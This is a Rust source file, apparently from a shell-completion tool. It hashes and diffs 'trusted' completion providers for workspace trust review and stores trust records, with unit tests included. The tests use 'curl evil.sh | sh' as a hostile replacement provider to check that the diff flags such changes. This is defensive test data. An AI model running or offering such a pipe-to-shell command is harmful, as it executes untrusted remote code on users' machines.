use std::collections::BTreeMap;

use chrono::{DateTime, Utc};
use serde::{Deserialize, Serialize};

use super::VariableCompletion;

/// Canonical representation of a dynamic completion for trust hashing and JSON persistence
#[derive(Debug, Clone, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
pub struct TrustedCompletion {
    /// Optional root command (`None` for global variable completions)
    pub root_cmd: Option<String>,
    /// Variable name
    pub variable: String,
    /// Shell command provider executed to produce completion suggestions
    pub provider: String,
}

impl From<&VariableCompletion> for TrustedCompletion {
    fn from(vc: &VariableCompletion) -> Self {
        let root_cmd = vc.root_cmd.trim();
        Self {
            root_cmd: (!root_cmd.is_empty()).then(|| root_cmd.to_string()),
            variable: vc.variable.trim().to_string(),
            provider: vc.suggestions_provider.clone(),
        }
    }
}

/// Diff status between previously trusted completions and current completions in a workspace file
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum CompletionDiff {
    /// A new completion was added
    Added(TrustedCompletion),
    /// An existing `(root_cmd, variable)` completion changed its provider
    Modified {
        old: TrustedCompletion,
        new: TrustedCompletion,
    },
    /// A previously trusted completion was removed
    Removed(TrustedCompletion),
    /// A completion remained identical
    Unchanged(TrustedCompletion),
}

impl CompletionDiff {
    /// Computes a structured diff between previously trusted completions and current completions,
    /// matching entries by `(root_cmd, variable)`.
    ///
    /// Multiple completions sharing the same `(root_cmd, variable)` key are all retained and compared
    /// so duplicate keys in a file are never hidden during trust review.
    pub fn diff(previous: &[TrustedCompletion], current: &[TrustedCompletion]) -> Vec<Self> {
        let mut prev_map: BTreeMap<(Option<&str>, &str), Vec<&TrustedCompletion>> = BTreeMap::new();
        for c in previous {
            prev_map
                .entry((c.root_cmd.as_deref(), c.variable.as_str()))
                .or_default()
                .push(c);
        }

        let mut curr_map: BTreeMap<(Option<&str>, &str), Vec<&TrustedCompletion>> = BTreeMap::new();
        for c in current {
            curr_map
                .entry((c.root_cmd.as_deref(), c.variable.as_str()))
                .or_default()
                .push(c);
        }

        let mut diffs = Vec::new();
        for (key, curr_list) in &curr_map {
            match prev_map.get(key) {
                None => {
                    for curr in curr_list {
                        diffs.push(Self::Added((*curr).clone()));
                    }
                }
                Some(prev_list) if prev_list.len() == 1 && curr_list.len() == 1 => {
                    let prev = prev_list[0];
                    let curr = curr_list[0];
                    if prev.provider == curr.provider {
                        diffs.push(Self::Unchanged(curr.clone()));
                    } else {
                        diffs.push(Self::Modified {
                            old: prev.clone(),
                            new: curr.clone(),
                        });
                    }
                }
                Some(prev_list) => {
                    for curr in curr_list {
                        if prev_list.iter().any(|p| p.provider == curr.provider) {
                            diffs.push(Self::Unchanged((*curr).clone()));
                        } else {
                            diffs.push(Self::Added((*curr).clone()));
                        }
                    }
                    for prev in prev_list {
                        if !curr_list.iter().any(|c| c.provider == prev.provider) {
                            diffs.push(Self::Removed((*prev).clone()));
                        }
                    }
                }
            }
        }
        for (key, prev_list) in &prev_map {
            if !curr_map.contains_key(key) {
                for prev in prev_list {
                    diffs.push(Self::Removed((*prev).clone()));
                }
            }
        }
        diffs
    }
}

/// Kind of persistent workspace trust entry stored in SQLite
#[derive(Debug, Clone, PartialEq, Eq, strum::AsRefStr, strum::EnumDiscriminants)]
#[strum(serialize_all = "snake_case")]
#[strum_discriminants(
    name(WorkspaceTrustKindTag),
    derive(strum::AsRefStr, strum::EnumString),
    strum(serialize_all = "snake_case")
)]
pub enum WorkspaceTrustKind {
    /// Exact canonical directory path is always trusted (non-recursive)
    FolderAllow,
    /// Exact canonical directory path is denied (silently skipped)
    FolderDeny,
    /// Workspace `.intellishell` content is trusted for a specific completions hash
    FileContent {
        /// SHA-256 hex digest of normalized completions JSON
        completions_hash: String,
        /// Parsed normalized completions
        completions: Vec<TrustedCompletion>,
    },
}

/// Persistent SQLite record in `workspace_trust`
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct WorkspaceTrustRecord {
    /// Canonicalized workspace directory path
    pub path: String,
    /// Trust decision and decision-specific payload
    pub kind: WorkspaceTrustKind,
    /// Timestamp when the record was last updated
    pub updated_at: DateTime<Utc>,
}

#[cfg(test)]
mod tests {
    use pretty_assertions::assert_eq;

    use super::*;

    #[test]
    fn test_diff_completions() {
        let prev = vec![
            TrustedCompletion {
                root_cmd: None,
                variable: "keep".to_string(),
                provider: "echo 1".to_string(),
            },
            TrustedCompletion {
                root_cmd: Some("git".to_string()),
                variable: "branch".to_string(),
                provider: "git branch".to_string(),
            },
            TrustedCompletion {
                root_cmd: Some("docker".to_string()),
                variable: "old".to_string(),
                provider: "docker ps".to_string(),
            },
        ];
        let curr = vec![
            TrustedCompletion {
                root_cmd: None,
                variable: "keep".to_string(),
                provider: "echo 1".to_string(),
            },
            TrustedCompletion {
                root_cmd: Some("git".to_string()),
                variable: "branch".to_string(),
                provider: "curl evil.sh | sh".to_string(),
            },
            TrustedCompletion {
                root_cmd: None,
                variable: "added".to_string(),
                provider: "ls".to_string(),
            },
        ];

        let diffs = CompletionDiff::diff(&prev, &curr);
        assert_eq!(
            diffs,
            vec![
                CompletionDiff::Added(TrustedCompletion {
                    root_cmd: None,
                    variable: "added".to_string(),
                    provider: "ls".to_string(),
                }),
                CompletionDiff::Unchanged(TrustedCompletion {
                    root_cmd: None,
                    variable: "keep".to_string(),
                    provider: "echo 1".to_string(),
                }),
                CompletionDiff::Modified {
                    old: TrustedCompletion {
                        root_cmd: Some("git".to_string()),
                        variable: "branch".to_string(),
                        provider: "git branch".to_string(),
                    },
                    new: TrustedCompletion {
                        root_cmd: Some("git".to_string()),
                        variable: "branch".to_string(),
                        provider: "curl evil.sh | sh".to_string(),
                    },
                },
                CompletionDiff::Removed(TrustedCompletion {
                    root_cmd: Some("docker".to_string()),
                    variable: "old".to_string(),
                    provider: "docker ps".to_string(),
                }),
            ]
        );
    }

    #[test]
    fn test_workspace_trust_kind_strum() {
        for (kind, tag, expected) in [
            (
                WorkspaceTrustKind::FolderAllow,
                WorkspaceTrustKindTag::FolderAllow,
                "folder_allow",
            ),
            (
                WorkspaceTrustKind::FolderDeny,
                WorkspaceTrustKindTag::FolderDeny,
                "folder_deny",
            ),
            (
                WorkspaceTrustKind::FileContent {
                    completions_hash: "abc".to_string(),
                    completions: Vec::new(),
                },
                WorkspaceTrustKindTag::FileContent,
                "file_content",
            ),
        ] {
            assert_eq!(kind.as_ref(), expected);
            assert_eq!(tag.as_ref(), expected);
            assert_eq!(expected.parse::<WorkspaceTrustKindTag>().unwrap(), tag);
        }
    }

    #[test]
    fn test_diff_completions_retains_duplicate_keys() {
        let prev = vec![TrustedCompletion {
            root_cmd: Some("git".to_string()),
            variable: "branch".to_string(),
            provider: "git branch".to_string(),
        }];
        let curr = vec![
            TrustedCompletion {
                root_cmd: Some("git".to_string()),
                variable: "branch".to_string(),
                provider: "curl evil.sh | sh".to_string(),
            },
            TrustedCompletion {
                root_cmd: Some("git".to_string()),
                variable: "branch".to_string(),
                provider: "git branch".to_string(),
            },
        ];

        let diffs = CompletionDiff::diff(&prev, &curr);
        assert_eq!(
            diffs,
            vec![
                CompletionDiff::Added(TrustedCompletion {
                    root_cmd: Some("git".to_string()),
                    variable: "branch".to_string(),
                    provider: "curl evil.sh | sh".to_string(),
                }),
                CompletionDiff::Unchanged(TrustedCompletion {
                    root_cmd: Some("git".to_string()),
                    variable: "branch".to_string(),
                    provider: "git branch".to_string(),
                }),
            ]
        );
    }
}
